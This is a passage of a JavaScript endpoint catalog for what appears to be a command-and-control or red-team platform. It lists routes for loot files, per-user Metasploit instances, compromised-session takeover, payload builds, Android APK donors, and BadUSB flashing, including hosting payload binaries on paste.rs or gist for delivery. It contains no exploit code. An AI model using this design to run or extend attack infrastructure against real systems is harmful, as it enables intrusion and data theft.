      desc: 'Admin Loot',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-loot-file', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/loot/file',
      title: 'Admin Delete Loot File',
      desc: 'Admin Delete Loot File',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-metrics-clear', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/metrics/clear',
      title: 'Admin Metrics Clear',
      desc: 'Admin Metrics Clear',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-metrics-history', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/metrics/history',
      title: 'Admin Metrics History',
      desc: 'Admin Metrics History',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-msf-check-update', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/msf/check-update',
      title: 'Msf Check Update',
      desc: 'Msf Check Update',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-msf-config', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/msf/config',
      title: 'Msf Get Config',
      desc: 'RPC credentials are per instance and generated locally — never returned.',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-msf-config', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/msf/config',
      title: 'Msf Set Config',
      desc: 'Msf Set Config',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-msf-info', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/msf/info',
      title: 'Msf Info',
      desc: 'Msf Info',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-msf-instances', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/msf/instances',
      title: 'Msf List Instances',
      desc: 'List all active per-user MSF instances.',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-msf-instances', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/msf/instances',
      title: 'Msf Kill All Instances',
      desc: 'Kill all per-user MSF instances.',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-msf-instances-user-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/msf/instances/{user_id}',
      title: 'Msf Kill Instance',
      desc: 'Kill a specific user\'s MSF instance.',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-msf-restart', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/msf/restart',
      title: 'Msf Restart',
      desc: 'Msf Restart',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-msf-start', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/msf/start',
      title: 'Msf Start',
      desc: 'Msf Start',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-msf-stop', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/msf/stop',
      title: 'Msf Stop',
      desc: 'Msf Stop',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-msf-update', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/msf/update',
      title: 'Msf Update',
      desc: 'Msf Update',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-notifications', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/notifications',
      title: 'Get Notifications',
      desc: 'Get Notifications',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-notifications-count', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/notifications/count',
      title: 'Get Notification Count',
      desc: 'Get Notification Count',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-notifications-read-all', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/notifications/read-all',
      title: 'Mark All Read',
      desc: 'Mark All Read',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-notifications-notif-id-read', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/notifications/{notif_id}/read',
      title: 'Mark Notification Read',
      desc: 'Mark Notification Read',
      scope: 'admin',
      params: [
        { name: 'notif_id', in: 'path', type: 'text', required: true, placeholder: 'notif_id' },
      ],
    },
    {
      id: 'get-api-admin-password-policy', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/password-policy',
      title: 'Get Password Policy',
      desc: 'Get Password Policy',
      scope: 'admin',
      params: [],
    },
    {
      id: 'put-api-admin-password-policy', cat: 'admin', adminOnly: true,
      method: 'PUT', path: '/api/admin/password-policy',
      title: 'Set Password Policy',
      desc: 'Set Password Policy',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-permissions', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/permissions',
      title: 'List All Permissions',
      desc: 'List All Permissions',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-permissions-defaults', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/permissions/defaults',
      title: 'Get Permission Defaults',
      desc: 'Get Permission Defaults',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-roles', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/roles',
      title: 'List Roles',
      desc: 'List Roles',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-server-config', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/server-config',
      title: 'Get Server Config',
      desc: 'Get Server Config',
      scope: 'admin',
      params: [],
    },
    {
      id: 'put-api-admin-server-config', cat: 'admin', adminOnly: true,
      method: 'PUT', path: '/api/admin/server-config',
      title: 'Set Server Config',
      desc: 'Set Server Config',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-server-drain', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/server/drain',
      title: 'Admin Server Drain Status',
      desc: 'Admin Server Drain Status',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-server-drain', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/server/drain',
      title: 'Admin Server Drain Toggle',
      desc: 'Admin Server Drain Toggle',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-server-restart', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/server/restart',
      title: 'Admin Server Restart',
      desc: 'Graceful restart: SIGTERM without disabling the systemd service (systemd will restart).',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-server-stop', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/server/stop',
      title: 'Admin Server Stop',
      desc: 'Disable the systemd service (if configured) and shut down the server process.',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-sessions', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/sessions',
      title: 'Admin Sessions',
      desc: 'Admin Sessions',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-sessions-bulk', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/sessions/bulk',
      title: 'Admin Bulk Sessions',
      desc: 'Admin Bulk Sessions',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-sessions-bulk-campaign', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/sessions/bulk/campaign',
      title: 'Admin Bulk Sessions Campaign',
      desc: 'Admin Bulk Sessions Campaign',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-sessions-bulk-reassign', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/sessions/bulk/reassign',
      title: 'Admin Bulk Sessions Reassign',
      desc: 'Admin Bulk Sessions Reassign',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-sessions-geo', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/sessions/geo',
      title: 'Admin Sessions Geo',
      desc: 'Admin Sessions Geo',
      scope: 'admin',
      params: [],
    },
    {
      id: 'delete-api-admin-sessions-geo-cache', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/sessions/geo/cache',
      title: 'Admin Clear Geo Cache',
      desc: 'Admin Clear Geo Cache',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-sessions-session-id', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/sessions/{session_id}',
      title: 'Admin Session Detail',
      desc: 'Admin Session Detail',
      scope: 'admin',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'get-api-admin-sessions-session-id-commands', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/sessions/{session_id}/commands',
      title: 'Admin Session Commands',
      desc: 'Admin Session Commands',
      scope: 'admin',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-admin-sessions-session-id-kill', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/sessions/{session_id}/kill',
      title: 'Admin Kill Session',
      desc: 'Admin Kill Session',
      scope: 'admin',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-admin-sessions-session-id-reassign', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/sessions/{session_id}/reassign',
      title: 'Admin Reassign Session',
      desc: 'Admin Reassign Session',
      scope: 'admin',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-admin-sessions-session-id-release', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/sessions/{session_id}/release',
      title: 'Admin Release Session',
      desc: 'Admin Release Session',
      scope: 'admin',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-admin-sessions-session-id-takeover', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/sessions/{session_id}/takeover',
      title: 'Admin Takeover Session',
      desc: 'Admin Takeover Session',
      scope: 'admin',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-admin-sessions-session-id-watch', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/sessions/{session_id}/watch',
      title: 'Admin Watch Session',
      desc: 'Admin Watch Session',
      scope: 'admin',
      params: [
        { name: 'session_id', in: 'path', type: 'text', required: true, placeholder: 'session_id' },
      ],
    },
    {
      id: 'post-api-admin-smtp-test', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/smtp/test',
      title: 'Test Smtp',
      desc: 'Test Smtp',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-stats', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/stats',
      title: 'Admin Stats',
      desc: 'Admin Stats',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-users-bulk', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/bulk',
      title: 'Bulk User Action',
      desc: 'Bulk User Action',
      scope: 'admin',
      params: [],
    },
    {
      id: 'get-api-admin-users-user-id-2fa', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/users/{user_id}/2fa',
      title: 'Get User 2Fa',
      desc: 'Get User 2Fa',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'delete-api-admin-users-user-id-2fa', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/users/{user_id}/2fa',
      title: 'Disable User 2Fa',
      desc: 'Disable User 2Fa',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-2fa-force', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/2fa/force',
      title: 'Force User 2Fa',
      desc: 'Force User 2Fa',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-users-user-id-activity', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/users/{user_id}/activity',
      title: 'Admin User Activity',
      desc: 'Admin User Activity',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-users-user-id-api-keys', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/users/{user_id}/api-keys',
      title: 'Admin User Api Keys',
      desc: 'Admin User Api Keys',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-expiry', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/expiry',
      title: 'Set User Expiry',
      desc: 'Set User Expiry',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-users-user-id-export', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/users/{user_id}/export',
      title: 'Export User Data',
      desc: 'Export User Data',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-extend', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/extend',
      title: 'Extend License',
      desc: 'Extend License',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-force-password-change', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/force_password_change',
      title: 'Force Password Change',
      desc: 'Force Password Change',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-users-user-id-logins', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/users/{user_id}/logins',
      title: 'Get User Logins',
      desc: 'Get User Logins',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-notes', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/notes',
      title: 'Add User Note',
      desc: 'Add User Note',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'delete-api-admin-users-user-id-notes-note-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/users/{user_id}/notes/{note_id}',
      title: 'Delete User Note',
      desc: 'Delete User Note',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
        { name: 'note_id', in: 'path', type: 'text', required: true, placeholder: 'note_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-revoke', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/revoke',
      title: 'Revoke User License',
      desc: 'Revoke User License',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-revoke-tokens', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/revoke_tokens',
      title: 'Revoke User Tokens',
      desc: 'Revoke User Tokens',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-role', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/role',
      title: 'Set User Role',
      desc: 'Set User Role',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-set-password', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/set_password',
      title: 'Admin Set Password',
      desc: 'Admin Set Password',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-status', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/status',
      title: 'Set User Status',
      desc: 'Set User Status',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-users-user-id-tags', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/users/{user_id}/tags',
      title: 'Get User Tags',
      desc: 'Get User Tags',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'post-api-admin-users-user-id-tags', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/users/{user_id}/tags',
      title: 'Add User Tag',
      desc: 'Add User Tag',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'delete-api-admin-users-user-id-tags-tag', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/users/{user_id}/tags/{tag}',
      title: 'Remove User Tag',
      desc: 'Remove User Tag',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
        { name: 'tag', in: 'path', type: 'text', required: true, placeholder: 'tag' },
      ],
    },
    {
      id: 'patch-api-admin-users-user-id-tier', cat: 'admin', adminOnly: true,
      method: 'PATCH', path: '/api/admin/users/{user_id}/tier',
      title: 'Patch User Tier',
      desc: 'Patch User Tier',
      scope: 'admin',
      params: [
        { name: 'user_id', in: 'path', type: 'text', required: true, placeholder: 'user_id' },
      ],
    },
    {
      id: 'get-api-admin-webhooks', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/webhooks',
      title: 'Admin List Webhooks',
      desc: 'Admin List Webhooks',
      scope: 'admin',
      params: [],
    },
    {
      id: 'post-api-admin-webhooks', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/webhooks',
      title: 'Admin Create Webhook',
      desc: 'Admin Create Webhook',
      scope: 'admin',
      params: [],
    },
    {
      id: 'put-api-admin-webhooks-webhook-id', cat: 'admin', adminOnly: true,
      method: 'PUT', path: '/api/admin/webhooks/{webhook_id}',
      title: 'Admin Update Webhook',
      desc: 'Admin Update Webhook',
      scope: 'admin',
      params: [
        { name: 'webhook_id', in: 'path', type: 'text', required: true, placeholder: 'webhook_id' },
      ],
    },
    {
      id: 'delete-api-admin-webhooks-webhook-id', cat: 'admin', adminOnly: true,
      method: 'DELETE', path: '/api/admin/webhooks/{webhook_id}',
      title: 'Admin Delete Webhook',
      desc: 'Admin Delete Webhook',
      scope: 'admin',
      params: [
        { name: 'webhook_id', in: 'path', type: 'text', required: true, placeholder: 'webhook_id' },
      ],
    },
    {
      id: 'get-api-admin-webhooks-webhook-id-log', cat: 'admin', adminOnly: true,
      method: 'GET', path: '/api/admin/webhooks/{webhook_id}/log',
      title: 'Admin Webhook Log',
      desc: 'Admin Webhook Log',
      scope: 'admin',
      params: [
        { name: 'webhook_id', in: 'path', type: 'text', required: true, placeholder: 'webhook_id' },
      ],
    },
    {
      id: 'post-api-admin-webhooks-webhook-id-test', cat: 'admin', adminOnly: true,
      method: 'POST', path: '/api/admin/webhooks/{webhook_id}/test',
      title: 'Admin Test Webhook',
      desc: 'Admin Test Webhook',
      scope: 'admin',
      params: [
        { name: 'webhook_id', in: 'path', type: 'text', required: true, placeholder: 'webhook_id' },
      ],
    },
    {
      id: 'get-api-android-donor-list', cat: 'system',
      method: 'GET', path: '/api/android/donor/list',
      title: 'List Apk Donors',
      desc: 'List Apk Donors',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-android-donor-upload', cat: 'system',
      method: 'POST', path: '/api/android/donor/upload',
      title: 'Upload Apk Donor',
      desc: 'Upload Apk Donor',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-announcements', cat: 'system',
      method: 'GET', path: '/api/announcements',
      title: 'Get Active Announcements',
      desc: 'Get Active Announcements',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-announcements-ann-id-dismiss', cat: 'system',
      method: 'POST', path: '/api/announcements/{ann_id}/dismiss',
      title: 'Dismiss User Announcement',
      desc: 'Dismiss User Announcement',
      scope: 'system',
      params: [
        { name: 'ann_id', in: 'path', type: 'text', required: true, placeholder: 'ann_id' },
      ],
    },
    {
      id: 'get-api-audit', cat: 'system',
      method: 'GET', path: '/api/audit',
      title: 'Get Audit Log',
      desc: 'Get Audit Log',
      scope: 'system',
      params: [],
    },
    {
      id: 'get-api-audit-timeline', cat: 'system',
      method: 'GET', path: '/api/audit/timeline',
      title: 'Get Timeline',
      desc: 'Get Timeline',
      scope: 'system',
      params: [],
    },
    {
      id: 'post-api-auth-email-confirm', cat: 'auth',
      method: 'POST', path: '/api/auth/email/confirm',
      title: 'Confirm Email',
      desc: 'Confirm Email',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-email-send-verify', cat: 'auth',
      method: 'POST', path: '/api/auth/email/send-verify',
      title: 'Resend Verify',
      desc: 'Resend Verify',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-email-set', cat: 'auth',
      method: 'POST', path: '/api/auth/email/set',
      title: 'Set Email',
      desc: 'Set Email',
      scope: 'auth',
      params: [],
    },
    {
      id: 'get-api-auth-invite-code', cat: 'auth',
      method: 'GET', path: '/api/auth/invite/{code}',
      title: 'Validate Invite',
      desc: 'Validate Invite',
      scope: 'auth',
      params: [
        { name: 'code', in: 'path', type: 'text', required: true, placeholder: 'code' },
      ],
    },
    {
      id: 'post-api-auth-invite-code-redeem', cat: 'auth',
      method: 'POST', path: '/api/auth/invite/{code}/redeem',
      title: 'Redeem Invite',
      desc: 'Redeem Invite',
      scope: 'auth',
      params: [
        { name: 'code', in: 'path', type: 'text', required: true, placeholder: 'code' },
      ],
    },
    {
      id: 'post-api-auth-login', cat: 'auth',
      method: 'POST', path: '/api/auth/login',
      title: 'Login',
      desc: 'Login',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-logout', cat: 'auth',
      method: 'POST', path: '/api/auth/logout',
      title: 'Logout',
      desc: 'Logout',
      scope: 'auth',
      params: [],
    },
    {
      id: 'get-api-auth-notifications-count', cat: 'auth',
      method: 'GET', path: '/api/auth/notifications/count',
      title: 'Get User Notification Count',
      desc: 'Get User Notification Count',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-notifications-read-all', cat: 'auth',
      method: 'POST', path: '/api/auth/notifications/read-all',
      title: 'Mark All User Notifications Read',
      desc: 'Mark All User Notifications Read',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-notifications-notif-id-read', cat: 'auth',
      method: 'POST', path: '/api/auth/notifications/{notif_id}/read',
      title: 'Mark User Notification Read',
      desc: 'Mark User Notification Read',
      scope: 'auth',
      params: [
        { name: 'notif_id', in: 'path', type: 'text', required: true, placeholder: 'notif_id' },
      ],
    },
    {
      id: 'post-api-auth-onboarding-complete', cat: 'auth',
      method: 'POST', path: '/api/auth/onboarding/complete',
      title: 'Onboarding Complete',
      desc: 'Onboarding Complete',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-password', cat: 'auth',
      method: 'POST', path: '/api/auth/password',
      title: 'Change Password',
      desc: 'Change Password',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-password-reset-confirm', cat: 'auth',
      method: 'POST', path: '/api/auth/password-reset/confirm',
      title: 'Confirm Password Reset',
      desc: 'Confirm Password Reset',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-password-reset-request', cat: 'auth',
      method: 'POST', path: '/api/auth/password-reset/request',
      title: 'Request Password Reset',
      desc: 'Request Password Reset',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-refresh', cat: 'auth',
      method: 'POST', path: '/api/auth/refresh',
      title: 'Refresh',
      desc: 'Refresh',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-register', cat: 'auth',
      method: 'POST', path: '/api/auth/register',
      title: 'Register',
      desc: 'Register',
      scope: 'auth',
      params: [],
    },
    {
      id: 'get-api-auth-sessions', cat: 'auth',
      method: 'GET', path: '/api/auth/sessions',
      title: 'List My Sessions',
      desc: 'Active refresh-token sessions for the calling user.',
      scope: 'auth',
      params: [],
    },
    {
      id: 'delete-api-auth-sessions', cat: 'auth',
      method: 'DELETE', path: '/api/auth/sessions',
      title: 'Revoke All My Sessions',
      desc: 'Revoke All My Sessions',
      scope: 'auth',
      params: [],
    },
    {
      id: 'delete-api-auth-sessions-token-id', cat: 'auth',
      method: 'DELETE', path: '/api/auth/sessions/{token_id}',
      title: 'Revoke My Session',
      desc: 'Revoke My Session',
      scope: 'auth',
      params: [
        { name: 'token_id', in: 'path', type: 'text', required: true, placeholder: 'token_id' },
      ],
    },
    {
      id: 'post-api-auth-totp-backup-codes-regenerate', cat: 'auth',
      method: 'POST', path: '/api/auth/totp/backup-codes/regenerate',
      title: 'Totp Regenerate Backup Codes',
      desc: 'Regenerate backup codes (requires a current TOTP code).',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-totp-disable', cat: 'auth',
      method: 'POST', path: '/api/auth/totp/disable',
      title: 'Totp Disable',
      desc: 'Disable TOTP (requires current TOTP code + password). Non-mandatory roles only.',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-totp-enable', cat: 'auth',
      method: 'POST', path: '/api/auth/totp/enable',
      title: 'Totp Enable',
      desc: 'Confirm a code for the pending secret and switch 2FA on.',
      scope: 'auth',
      params: [],
    },
    {
      id: 'delete-api-auth-totp-pending', cat: 'auth',
      method: 'DELETE', path: '/api/auth/totp/pending',
      title: 'Totp Discard Pending',
      desc: 'Throw away an unconfirmed enrolment so a fresh secret can be issued.',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-totp-recover', cat: 'auth',
      method: 'POST', path: '/api/auth/totp/recover',
      title: 'Totp Recover',
      desc: 'Password + unused backup code → clear 2FA so the operator can re-enrol.',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-totp-setup', cat: 'auth',
      method: 'POST', path: '/api/auth/totp/setup',
      title: 'Totp Setup',
      desc: 'Return a fresh secret + QR for an account.',
      scope: 'auth',
      params: [],
    },
    {
      id: 'get-api-auth-totp-status', cat: 'auth',
      method: 'GET', path: '/api/auth/totp/status',
      title: 'Totp Status',
      desc: 'Totp Status',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-auth-totp-verify', cat: 'auth',
      method: 'POST', path: '/api/auth/totp/verify',
      title: 'Totp Verify',
      desc: 'Complete a login by verifying a TOTP code or a backup code.',
      scope: 'auth',
      params: [],
    },
    {
      id: 'get-api-auth-users-search', cat: 'auth',
      method: 'GET', path: '/api/auth/users/search',
      title: 'Search Users',
      desc: 'Search Users',
      scope: 'auth',
      params: [],
    },
    {
      id: 'post-api-badusb-flash', cat: 'badusb',
      method: 'POST', path: '/api/badusb/flash',
      title: 'Flash Sketch',
      desc: 'Flash Sketch',
      scope: 'badusb',
      params: [],
    },
    {
      id: 'post-api-badusb-host', cat: 'badusb',
      method: 'POST', path: '/api/badusb/host',
      title: 'Host Payload',
      desc: 'Upload a build\'s binary to paste.rs or gist for BadUSB delivery.',
      scope: 'badusb',
      params: [],
    },
    {
      id: 'post-api-badusb-trust-start', cat: 'badusb',
      method: 'POST', path: '/api/badusb/trust/start',
      title: 'Start Trust Agent',
      desc: 'Start Trust Agent',
      scope: 'badusb',
      params: [],
    },
    {
      id: 'get-api-badusb-trust-status', cat: 'badusb',
      method: 'GET', path: '/api/badusb/trust/status',
      title: 'Trust Agent Status',
      desc: 'Trust Agent Status',
      scope: 'badusb',
      params: [],
    },
    {
      id: 'post-api-badusb-trust-stop', cat: 'badusb',
      method: 'POST', path: '/api/badusb/trust/stop',
      title: 'Stop Trust Agent',
      desc: 'Stop Trust Agent',
      scope: 'badusb',
      params: [],
    },
    {
      id: 'delete-api-builds-presets-preset-id', cat: 'builds',
      method: 'DELETE', path: '/api/builds/presets/{preset_id}',
      title: 'Delete Preset',
      desc: 'Delete Preset',
      scope: 'builds',
      params: [
        { name: 'preset_id', in: 'path', type: 'text', required: true, placeholder: 'preset_id' },
      ],
    },
    {
      id: 'get-api-builds-build-id-source', cat: 'builds',
      method: 'GET', path: '/api/builds/{build_id}/source',
      title: 'View Source',
      desc: 'View Source',
      scope: 'builds',
      params: [
        { name: 'build_id', in: 'path', type: 'text', required: true, placeholder: 'build_id' },
      ],
    },
    {
      id: 'get-api-campaigns-campaign-id-my-role', cat: 'campaigns',
      method: 'GET', path: '/api/campaigns/{campaign_id}/my_role',
      title: 'Get My Role',
      desc: 'Get My Role',
      scope: 'campaigns',
      params: [
        { name: 'campaign_id', in: 'path', type: 'text', required: true, placeholder: 'campaign_id' },
      ],
    },
    {
      id: 'get-api-chat-attachments-att-id', cat: 'system',
      method: 'GET', path: '/api/chat/attachments/{att_id}',
      title: 'Get Attachment',
      desc: 'Get Attachment',
      scope: 'system',
      params: [
        { name: 'att_id', in: 'path', type: 'text', required: true, placeholder: 'att_id' },
      ],
    },
    {
      id: 'post-api-chat-block', cat: 'system',
      method: 'POST', path: '/api/chat/block',
      title: 'Block User',
      desc: 'Block User',
      scope: 'system',
